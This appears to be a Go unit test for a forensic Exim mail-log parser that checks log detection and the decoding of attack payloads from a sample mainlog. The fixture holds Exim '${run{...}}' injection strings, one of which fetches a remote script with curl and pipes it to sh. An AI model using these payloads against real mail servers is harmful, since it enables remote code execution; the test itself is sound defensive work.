package eximlog

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func TestDetectAndConfirmContent(t *testing.T) {
	p := New()
	for _, ok := range []string{
		"var/log/exim4/mainlog",
		"var/log/exim4/rejectlog",
		"var/log/exim4/paniclog",
		"var/log/exim4/mainlog.1",
		"var/log/exim4/rejectlog.1",
		"var/log/exim4/mainlog-20260115",
		"main.log",
	} {
		if !p.Detect(ok) {
			t.Errorf("Detect(%q) = false, want true", ok)
		}
	}
	for _, no := range []string{
		"var/log/exim4/mainlog.2.gz",
		"var/log/exim4/rejectlog.1.xz",
		"var/log/syslog",
		"var/log/postgresql.log",
		"README.txt",
	} {
		if p.Detect(no) {
			t.Errorf("Detect(%q) = true, want false", no)
		}
	}

	validSamples := []string{
		"2019-06-15 10:22:01 1hc3ab-000123-45 <= <> H=client.example [203.0.113.45] P=esmtp S=612\n",
		"2019-06-15 10:22:02 H=(scanner) [203.0.113.45] F=<a@example.com> rejected RCPT <b@localhost>: Unrouteable address\n",
		"2019-06-15 10:22:03 exim 4.91 daemon started: pid=1042, -q30m, listening for SMTP on port 25\n",
		"2019-06-15 10:22:04 SMTP connection from [198.51.100.2]:44210 lost\n",
	}
	for _, sample := range validSamples {
		if !p.ConfirmContent([]byte(sample)) {
			t.Errorf("ConfirmContent(%q) = false, want true", sample)
		}
		if !p.DetectContent([]byte(sample)) {
			t.Errorf("DetectContent(%q) = false, want true", sample)
		}
	}

	invalidSamples := []string{
		"",
		"\x00binary",
		"2024-10-24 06:49:37.710 UTC [1234] LOG:  database system is ready\n",
		"2024-10-24 06:49:37 install curl:amd64 <none> 7.81.0\n",
		"Jan 15 09:00:00 host sshd[123]: Accepted publickey\n",
	}
	for _, sample := range invalidSamples {
		if p.ConfirmContent([]byte(sample)) {
			t.Errorf("ConfirmContent(%q) = true, want false", sample)
		}
	}
}

func TestParse_Exim4LogAndPayloadDecoding(t *testing.T) {
	body := strings.Join([]string{
		`2019-06-15 10:22:01 1hc3ab-000123-45 <= <> H=attacker.example [203.0.113.45] P=esmtp S=612`,
		`2019-06-15 10:22:01 1hc3ab-000123-45 => ${run{\x2fbin\x2fsh\t-c\t\x22curl\thttp://203.0.113.45/p.sh|sh\x22}}@localhost R=localuser T=local_delivery`,
		`2019-06-15 10:22:01 1hc3ab-000123-45 Completed`,
		`2019-06-15 10:22:02 +0200 H=(probe) [198.51.100.9] F=<bad@example.invalid> rejected RCPT <root+${run{/bin/sh -c id}}@localhost>: Unrouteable address`,
		`2019-06-15 10:22:05 exim 4.91 daemon started: pid=1042, -q30m, listening for SMTP on port 25`,
	}, "\n") + "\n"

	dir := t.TempDir()
	path := filepath.Join(dir, "mainlog")
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}

	res, err := New().ParseWithContext(path, parsers.ParseContext{EvidencePath: "var/log/exim4/mainlog"})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 5 {
		t.Fatalf("got %d events, want 5", len(res.Events))
	}

	e0 := res.Events[0]
	if e0.EventType != model.EventServiceMessage || e0.ArtifactType != model.ArtifactEximLog {
		t.Errorf("e0 type/artifact = %q/%q", e0.EventType, e0.ArtifactType)
	}
	if e0.NetworkSource != "203.0.113.45" || e0.Extra["queue_id"] != "1hc3ab-000123-45" || e0.Extra["direction"] != "arrival" || e0.Extra["protocol"] != "esmtp" {
		t.Errorf("e0 fields unexpected: ip=%q extra=%+v", e0.NetworkSource, e0.Extra)
	}
	wantTS0 := time.Date(2019, 6, 15, 10, 22, 1, 0, time.UTC)
	if !e0.Timestamp.Equal(wantTS0) {
		t.Errorf("e0 timestamp = %v, want %v", e0.Timestamp, wantTS0)
	}

	e1 := res.Events[1]
	if !strings.Contains(e1.CommandLine, `${run{/bin/sh -c "curl http://203.0.113.45/p.sh|sh"}}`) {
		t.Errorf("e1 decoded payload = %q", e1.CommandLine)
	}
	if e1.Extra["direction"] != "delivery" {
		t.Errorf("e1 direction = %q, want delivery", e1.Extra["direction"])
	}

	e3 := res.Events[3]
	wantTS3 := time.Date(2019, 6, 15, 8, 22, 2, 0, time.UTC)
	if !e3.Timestamp.Equal(wantTS3) {
		t.Errorf("e3 UTC timestamp = %v, want %v", e3.Timestamp, wantTS3)
	}
	if e3.NetworkSource != "198.51.100.9" || e3.Extra["sender"] != "bad@example.invalid" || e3.Extra["category"] != "exim_reject" {
		t.Errorf("e3 unexpected: ip=%q extra=%+v", e3.NetworkSource, e3.Extra)
	}
	if !strings.Contains(e3.CommandLine, "${run{/bin/sh -c id}}") {
		t.Errorf("e3 command_line = %q", e3.CommandLine)
	}
}
